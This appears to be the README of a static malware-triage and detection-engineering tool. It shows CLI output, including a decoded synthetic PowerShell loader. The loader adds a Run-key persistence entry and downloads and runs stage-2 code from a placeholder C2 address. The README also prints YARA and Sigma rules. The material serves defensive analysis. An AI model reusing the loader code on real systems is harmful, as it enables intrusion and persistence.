<div align="center">

# MAA: Malware Analysis Anything

### Static-first malware triage, multi-layer script deobfuscation, and YARA/Sigma detection engineering over MCP and CLI.

**Triage suspicious binaries, peel multi-layer obfuscated scripts, extract IOCs, map MITRE ATT&CK techniques, and emit valid YARA and Sigma rules—with every claim anchored to an `Observed` / `Inferred` / `Unknown` evidence ledger.**

[![GitHub stars](https://img.shields.io/github/stars/zany4r/maa?style=flat-square&logo=github)](https://github.com/zany4r/maa/stargazers)
[![MIT license](https://img.shields.io/badge/license-MIT-f4c430?style=flat-square)](LICENSE)
[![Node.js](https://img.shields.io/badge/node-%3E%3D20.0.0-339933?style=flat-square&logo=node.js&logoColor=white)](https://nodejs.org/)
[![MCP Server](https://img.shields.io/badge/MCP-17%20Tools-7c3aed?style=flat-square)](mcp.json)
[![Supported platforms: macOS, Windows, and Linux](https://img.shields.io/badge/macOS%20%7C%20Windows%20%7C%20Linux-4493F8?style=flat-square)](#quick-start)

[Quick Start](#quick-start) · [Before and After](#before-and-after) · [What MAA Does (and Does Not Do)](#what-maa-does-and-does-not-do) · [Evidence Lineage](#how-evidence-lineage-prevents-agent-hallucination) · [MCP Tools](#mcp-tools-and-cli) · [Showcases](#reproducible-showcases)

```bash
npx -y malware-analysis-anything setup
```

</div>

<div align="center">
  <img src="docs/assets/demo.gif" alt="MAA terminal demo: PE triage, PowerShell deobfuscation, YARA and Sigma generation" width="900" />
</div>

> [!IMPORTANT]
> **MAA is strictly static-first.** It never executes target binaries, scripts, or macros.
> Core PE32/PE32+/ELF/Mach-O parsing, Shannon entropy, script deobfuscation, IOC extraction, MITRE ATT&CK mapping, YARA scanning/generation, and Sigma generation run in pure TypeScript with **zero external dependencies**.
> When Ghidra Headless, IDA Pro, JADX, Rizin, `yara`, `floss`, or `diec` are installed locally, MAA discovers and integrates them automatically.

---

## Before and After

Feed an unreadable, multi-layer payload in; get decoded Stage-2 logic, defanged IOCs, YARA, and valid Sigma YAML out. Every output below is unedited CLI output from [`showcases/`](showcases/README.md).

### 1. Multi-layer PowerShell deobfuscation (`maa deobf`)

**Input** ([`showcases/case1-powershell-loader/payload.ps1`](showcases/case1-powershell-loader/payload.ps1)):

```powershell
powershell.exe -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -EncodedCommand JAByAGEAdwAgAD0AIABbAFMAeQBzAHQAZQBtAC4AQwBvAG4AdgBlAHIAdABdADoAOgBGAHIAbwBtAEIAYQBzAGUANgA0AFMAdAByAGkAbgBnACgAJwBIADQAcwBJAEEAQQBBAEEAQQBBAEEAQQBDAG0AMgBTAFQAMgB2AGoATQBCAEQARgA3AC8ANABVAFEAOQBiAGcAQgBGAGIASwBIADkASwB5AG0ANQBLAEQAUwBYAGQAcABLAFUAbABEAG4AVABRAFgAdwA2AEoASQBZADEAdABiAFIAVABMAFMATwBFADcASwBmAHYAagBGAGEAUQBzADkAOQBEADcAdgAvAGQANwBNAG0AMgArAFEAaQBRAEkAaABuAEMAMQBWAFMARgBwAEMAUgBxAEoARQBOAGcASABqAGgARQBJAFAAaABUADUAUgA0AHgARQBLADUAMgBHAFoAcABoAEEAcQAxADAAbwBSAEUAUABvAEsAQwAyAEYATABWAEkATQBvAGwAcABPAHQATgB6AEMASABwAEMASwBxAFoAOABQAGgAKwBPAGMAUABmAGoAWABtADQAOQBHAEkAVAB5AGYARAAwAEQAbABPAGUAQgAzAEcAUwBSAFQAdgBVAFUAaABuAFAAOAAzAEsAQwBjAGUAVABPAE4AUQBHAHUAYgBaAEgAWQBiAFEAYQB5AGcAcgBsAGkANwBaAEoARgBOAGYAbwBnAHcANgAwAEYAbABUAEIASABIAG8AeAAyAHUATQBzAFgAYQA5AHYAMAAwADIAYQBMADcAWAAwAEwAcgBpAEMAOABwADIAMgB5AHIAVQBoAEQAMABkAFoAdQBVAEIALwBtAGwAbwBKAHcAZwA3AFkAaQAyAEsAUAA1AFEATwBlAE8AKwBEAGQAdwAyAEkANwB5AHoATgBYAFUAQwBzADgAZgBxAEYAZgBOAE4ANgBqAHAAZQBjAE8ANgBtAHoAKwAxAE4AZwBrAFcAbQBIAEwANwBnAGsAUABhACsAOQBxADkASABRAEcAZABnAG4AegBZAGMAdABXADQAbwBDAFEAdgBEAHQAcwBMACsARABzAEsAQgBOAGcAegA4AEkAMABDAEwAMwBhAHQAZQBoAEQAaABjAFkAQQBhADYASABTAFMAcQBFAEYAVgBtAGkARAA4AEgAbQA3AEgAcgBBAFAAdwB1AFoAYwBJADIAVABrAHQAUwAyAEIALwBYAFoAZQBJAHYAeQBEAHgANABiAFkAcQBqAEUAbQBpAGwAcwBKAGMAKwBoAFMAUABlADcALwBvAGkAVABJAHoAbwBIAHcAdwBGAGQASQBmAEkAZgA3AGgAZABGAG8AcQBaAHYAaQBkADkAZwBWAEcASABpAHEAVgBEAC8AWgBCAHYAUQBzAEwAZABGAFMAOABoADIAUwBwAFgAdgBWAHgAbwBqAGgARgBSADkAQgAvAHoAMAA3AHIARABZAHcASAB2AEgAUgBEAGUAeQAwAHYAWgA3AGUAdwBPAGwANgBPAGsAZwBHAFUAYQB3AEUAQwBaAGgARABaADMAbgByAFcAdAB2ADkAeABWAHUANgAvAGwAdgB2AGcAKwBqAGUASAB0ADAATABzAGwAKwBuADIAbQBQAG8AVABnAGMAWAAwAFgAOQBiAFYAMgBvAHQAVwB3AEkAQQBBAEEAPQA9ACcAKQA7ACAA...
```

**Output** (`npx -y malware-analysis-anything deobf showcases/case1-powershell-loader/payload.ps1`):

```text
Malware Analysis Anything (maa) v1.0.0
Static-first, evidence-backed malware triage, deobfuscation, YARA/Sigma & MITRE ATT&CK.

Language:       powershell
Layers Decoded: 2
Extracted URLs: http://198.51.100.42/stage2.ps1, http://c2.example.invalid/checkin

Deobfuscated Output:
$raw = # Safe synthetic Stage-2 loader fixture for MAA showcase (defanged)
$c2Url = 'http://198.51.100.42/stage2.ps1'
$beacon = 'http://c2.example.invalid/checkin'
$persistPath = "$env:APPDATA\Microsoft\Windows\svchost_update.ps1"
$regKey = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run'
New-ItemProperty -Path $regKey -Name 'WindowsUpdateSvc' -Value "powershell -w hidden -file $persistPath" -PropertyType String -Force | Out-Null
$wc = New-Object System.Net.WebClient
$wc.Headers.Add('User-Agent', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64)')
$data = $wc.DownloadString($c2Url)
Invoke-Expression $data; $ms = New-Object IO.MemoryStream(,$raw); $gs = New-Object IO.Compression.GzipStream($ms,[IO.Compression.CompressionMode]::Decompress); $sr = New-Object IO.StreamReader($gs); IEX ($sr.ReadToEnd())
```

### 2. PE32+ static triage and detection engineering (`maa triage`, `maa yara --generate`, `maa sigma`)

**Triage** (`npx -y malware-analysis-anything triage showcases/case3-synthetic-pe/synthetic_loader.bin`):

```text
Sample:         synthetic_loader.bin (pe32+)
SHA-256:        a99a1dae821127e6e0421c9817fb998475a995322e55f95c583e9d4316cc3bcf
Size / Entropy: 3584 bytes / 1.3898 bits
Verdict:        MALICIOUS (89/100, CRITICAL)
Family:         Loader/Dropper
Counts:         IOCs=6 | AntiAnalysis=2 | YARA=1 | MITRE=4

YARA Matches:
  • RAT_Process_Injection_APIs [rat, injection]

MITRE ATT&CK:
  • T1055 Process Injection (Defense Evasion)
  • T1547 Boot or Logon Autostart Execution (Persistence)
  • T1497 Virtualization/Sandbox Evasion (Defense Evasion)
  • T1622 IsDebuggerPresent API (Defense Evasion)

Summary: Sample "synthetic_loader.bin" (pe32+) scored 89/100 (CRITICAL, verdict: malicious, classification: Loader/Dropper).
```

**Generated YARA** (`maa yara showcases/case3-synthetic-pe/synthetic_loader.bin --generate`):

```yara
rule MAA_synthetic_loader_bin {
  meta:
    description = "Auto-generated YARA rule by Malware Analysis Anything"
    author = "Malware Analysis Anything (MAA)"
    severity = "critical"
    sha256 = "a99a1dae821127e6e0421c9817fb998475a995322e55f95c583e9d4316cc3bcf"
    md5 = "1d7a2d6c9ffa8955e5a54e5ccdb47438"
  strings:
    $s1 = "`.rdata" ascii wide
    $s2 = "@.idata" ascii wide
    $s3 = "http://192.0.2.99/gate.php" ascii wide
    $s4 = "http://telemetry.example.invalid/v1/report" ascii wide
    $s5 = "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run" ascii wide
    $s6 = "Global\\SyntheticLoaderShowcase_01" ascii wide
    $s7 = "Mozilla/5.0 (Windows NT 10.0; Win64; x64)" ascii wide
    $s8 = "SeDebugPrivilege" ascii wide
    $s9 = "KERNEL32.dll" ascii wide
    $s10 = "VirtualAlloc" ascii wide
    $s11 = "WriteProcessMemory" ascii wide
  condition:
    2 of ($s*)
}
```

**Generated Sigma** (`maa sigma showcases/case3-synthetic-pe/synthetic_loader.bin`):

```yaml
title: 'MAA - synthetic_loader.bin - Suspicious Network Indicators'
id: 9d10ca7b-307c-4ecf-9f95-60acfe932355
status: experimental
description: Detects outbound network connections or DNS queries to observed malware IOCs.
author: Malware Analysis Anything (MAA)
logsource:
  category: network_connection
  product: windows
detection:
  selection_ip:
    DestinationIp:
      - '192.0.2.99'
  condition: selection_ip
falsepositives:
  - Legitimate administrative or developer traffic to shared cloud endpoints
level: high
tags:
  - attack.defense_evasion
  - attack.persistence
  - attack.t1055
  - attack.t1547
  - attack.t1497
  - attack.t1622
```

---

## Quick Start

### 1. One-command MCP setup (recommended)

Auto-detects installed MCP clients (**Claude Desktop**, **Claude Code**, **Cursor**, **Antigravity**, **Windsurf**, **VS Code**), previews the exact unified config diff, backs up existing configs to `<path>.bak.<timestamp>`, and registers `maa`:

```bash
npx -y malware-analysis-anything setup
```

Useful `setup` flags:

```bash
# Preview config changes without modifying any files
npx -y malware-analysis-anything setup --dry-run

# Apply non-interactively to a specific client
npx -y malware-analysis-anything setup --client cursor --yes

# Register a local build (node dist/mcp/server.js) instead of npx
npx -y malware-analysis-anything setup --local
```

Or run the stdio MCP server directly:

```bash
npx -y malware-analysis-anything mcp
```

### 2. Run from source

```bash
git clone https://github.com/zany4r/maa.git
cd maa
npm install
npm run build
node dist/cli/index.js --help
```

### 3. CLI workflows

```bash
# Check which local RE/malware engines (Ghidra, IDA Pro, JADX, Rizin, YARA, FLOSS, diec) are available
npx -y malware-analysis-anything engines

# Full static triage (headers, entropy, IOCs, anti-analysis, YARA, MITRE ATT&CK, verdict)
npx -y malware-analysis-anything triage ./sample.exe --out ./triage.json --json

# Multi-layer script deobfuscation (PowerShell, Batch, JS, VBA)
npx -y malware-analysis-anything deobf ./payload.ps1

# Audit Ghidra/IDA/JADX decompiled code for C2 loops, injection, or credential theft
npx -y malware-analysis-anything analyze-code ./decompiled.c --lang c

# Extract Network, Host, and Crypto IOCs
npx -y malware-analysis-anything iocs ./sample.exe --json

# Scan with built-in/custom YARA rules, or auto-generate YARA / Sigma rules
npx -y malware-analysis-anything yara ./sample.exe --rules ./custom.yar
npx -y malware-analysis-anything yara ./sample.exe --generate --out ./rule.yar
npx -y malware-analysis-anything sigma ./sample.exe --out ./rule.yml

# Generate a full Observed / Inferred / Unknown Markdown analyst report
npx -y malware-analysis-anything report ./sample.exe --out ./report.md
```

---

## What MAA Does (and Does Not Do)

MAA is a **static triage and detection-engineering layer in front of Ghidra, IDA Pro, and human reverse engineers**. It is not a dynamic sandbox and does not replace deep manual reversing.

| What MAA Does | What MAA Does Not Do |
| :--- | :--- |
| Parses PE32/PE32+, ELF, and Mach-O headers, sections, entropy, imphash, IAT/EAT, TLS callbacks, and overlays statically in TypeScript. | Does **not** execute samples, emulate CPU instructions, or detonate binaries in a sandbox. |
| Unwraps common script obfuscation layers (PowerShell `-EncodedCommand`/Gzip/UTF-16LE, Batch `SET` chains, JS `Buffer.from`/`String.fromCharCode`, VBA) iteratively. | Does **not** unpack custom native packers (Themida, VMProtect, custom crypters) at runtime—if a binary is packed, MAA flags high-entropy/anomalous sections as an `Unknown` coverage gap. |
| Audits Ghidra/IDA/JADX decompiled output and extracts IOCs, anti-analysis checks, MITRE ATT&CK mappings, YARA rules, and Sigma YAML. | Does **not** replace Ghidra/IDA for control-flow recovery, type reconstruction, or complex protocol reversing. |
| Anchors every claim to an `EvidenceLedger` with `Observed`, `Inferred`, and `Unknown` tiers so an LLM agent cannot invent hashes or behaviors. | Does **not** guarantee zero false positives on dual-use admin tools or packed legitimate software; treat generated YARA/Sigma as triage starting points before production deployment. |

---

## How Evidence Lineage Prevents Agent Hallucination

When an LLM triages a binary, the failure mode is **confabulation**: citing an API it didn't see, claiming a sample is "ransomware" without pointing to the encryption loop, or hiding what it failed to inspect (such as a high-entropy packed section).

MAA enforces structural separation in [`EvidenceLedger`](src/evidence/ledger.ts):

1. **Session & Root Evidence (`smp_...` / `ev_...`)**: `open_sample` hashes the file (`SHA-256`, `SHA-1`, `MD5`, size, Shannon entropy) and writes a root `file` evidence record with `parent_evidence_id: null`.
2. **Lineage via `parent_evidence_id`**: Every downstream extraction—PE headers, decoded script layers, IOC hits, anti-analysis patterns, YARA matches, MITRE mappings, and final verdicts—writes an `EvidenceRecord` pointing back to the `parent_evidence_id` that produced it.
3. **Three Epistemic Tiers**:
   - **`Observed`**: Deterministic bytes, hashes, section tables, import names, exact regex/YARA matches, and decoded strings directly present in the sample or deobfuscated layer.
   - **`Inferred`**: Behavioral classifications, threat scores (`0–100`), family labels, and MITRE ATT&CK technique mappings derived from `Observed` records.
   - **`Unknown`**: Explicit coverage gaps—for example, high-entropy/packed sections (`> 7.0` bits/byte), stripped symbols, or runtime-only C2 resolution that static analysis cannot see.

Agents can inspect any step of the chain at any time via `get_evidence` (`evidence_id` or `sample_id`).

---

## MCP Tools and CLI

MAA exposes **17 MCP tools** over stdio (defined in [`src/mcp/server.ts`](src/mcp/server.ts) and [`mcp.json`](mcp.json)):

| MCP Tool | CLI Equivalent | Purpose |
| :--- | :--- | :--- |
| `maa_engines_status` | `maa engines` | Discover installed RE & malware engines (Built-in, Ghidra, IDA Pro, JADX, Rizin, YARA, FLOSS, `diec`). |
| `open_sample` | — | Open a sample session (`smp_...`), compute SHA-256/SHA-1/MD5 and entropy, and detect format. |
| `close_sample` | — | Close an active sample session and release retained memory. |
| `triage_sample` | `maa triage <file>` | Run full static triage: headers, strings, packers, IOCs, anti-analysis, YARA, MITRE ATT&CK, and verdict. |
| `analyze_pe_elf` | `maa triage <file>` | Deep PE32/PE32+ (sections, imphash, IAT/EAT, TLS, `.rsrc`, overlay) or ELF/Mach-O hardening analysis. |
| `extract_iocs` | `maa iocs <file>` | Extract Network (IP/URL/domain/`.onion`/webhooks), Host (registry/mutex/services), and Crypto IOCs. |
| `detect_anti_analysis` | `maa scan <file>` | Detect anti-debug, anti-VM, anti-sandbox, timing, direct syscall, and AMSI/ETW bypass patterns. |
| `scan_yara` | `maa yara <file>` | Scan binaries, scripts, or text against built-in malware rules or `--rules <path>`. |
| `generate_yara` | `maa yara <file> --generate` | Auto-generate a YARA rule from a sample's unique strings, hashes, and magic bytes. |
| `generate_sigma` | `maa sigma <file>` | Auto-generate Sigma YAML behavioral detection rules from extracted IOCs and MITRE ATT&CK tags. |
| `deobfuscate_script` | `maa deobf <file>` | Iteratively decode PowerShell, Batch, JavaScript/Node.js, and VBA macro obfuscation layers. |
| `analyze_decompiled_code` | `maa analyze-code <file>` | Hunt for malicious logic inside Ghidra/IDA/JADX/Rizin decompiled code or disassembled output. |
| `map_mitre_attack` | `maa mitre <file>` | Map observed APIs, behaviors, and IOCs to MITRE ATT&CK tactics/techniques and malware family. |
| `inspect_archive_malware` | `maa scan <file>` | Inventory ZIP, APK, JAR, Electron ASAR, PyInstaller CArchive, OLE2, and `.pyc` headers. |
| `hunt_shellcode` | `maa scan <file>` | Scan raw buffers or binaries for x86/x64 NOP sleds, PEB/TEB walking, egg-hunters, and syscall stubs. |
| `generate_malware_report` | `maa report <file>` | Generate a complete `Observed` / `Inferred` / `Unknown` Markdown or JSON malware analysis report. |
| `get_evidence` | — | Retrieve retained `EvidenceLedger` records and `parent_evidence_id` lineage. |

---

## Reproducible Showcases

All three fixtures in [`showcases/`](showcases/README.md) are safe, defanged, synthetic samples using RFC-5737 TEST-NET IPs and RFC-2606 `.invalid` domains:

- **Case 1 — Multi-layer PowerShell loader** ([`showcases/case1-powershell-loader/`](showcases/case1-powershell-loader/)): UTF-16LE `-EncodedCommand` wrapping a Gzip-compressed `FromBase64String` Stage-2 downloader (`Layers Decoded: 2`, extracted C2 URLs, YARA, Sigma).
- **Case 2 — Electron/Node stealer script** ([`showcases/case2-electron-stealer/`](showcases/case2-electron-stealer/)): Base64 `Buffer.from` + `String.fromCharCode` obfuscation, browser/Discord/SSH/AWS credential path targeting, and `HKCU\...\Run` persistence.
- **Case 3 — Synthetic PE32+ loader** ([`showcases/case3-synthetic-pe/`](showcases/case3-synthetic-pe/)): Valid AMD64 PE with `.text`/`.rdata`/`.idata`, `VirtualAlloc`/`WriteProcessMemory`/`CreateRemoteThread`/`IsDebuggerPresent` imports, `89/100 CRITICAL` verdict, `RAT_Process_Injection_APIs` YARA hit, and valid multi-document Sigma YAML.

---

## Supported Engines

- **Built-in TypeScript Engine** *(Always Ready)*: Zero-dependency PE/ELF/Mach-O parser, entropy & packer detector, string extractor, archive/shellcode scanner, multi-layer script deobfuscator, decompiled-code analyzer, IOC extractor, MITRE mapper, YARA scanner/generator, and Sigma generator.
- **Ghidra Headless** *(Optional, Free)*: Auto-detected from `GHIDRA_INSTALL_DIR` or standard install paths; runs [`MaaGhidraAnalyzer.java`](bridge/ghidra/MaaGhidraAnalyzer.java) for automated pseudocode and suspicious API xref extraction.
- **IDA Pro / Hex-Rays** *(Optional)*: Integrated via [`maa_ida_bridge.py`](bridge/ida/maa_ida_bridge.py) for `idat64` headless or IDA Python exports.
- **JADX / Rizin / radare2 / YARA / FLOSS / `diec`** *(Optional)*: Auto-discovered when available on `PATH`.

---

## Client Integration and Safety

- **Bundled manifests**: [`mcp.json`](mcp.json), [`.claude-plugin/plugin.json`](.claude-plugin/plugin.json), [`.cursor-plugin/plugin.json`](.cursor-plugin/plugin.json), and [`skills/malware-analysis-anything/SKILL.md`](skills/malware-analysis-anything/SKILL.md).
- **Safety**: MAA is strictly static-first, but always handle live malware inside an isolated VM or air-gapped lab. See [`DISCLAIMER.md`](DISCLAIMER.md) and [`SECURITY.md`](SECURITY.md).

## License & Docs

- [MIT License](LICENSE)
- [Contributing Guide](CONTRIBUTING.md)
- [Security Policy](SECURITY.md)
- [Disclaimer](DISCLAIMER.md)
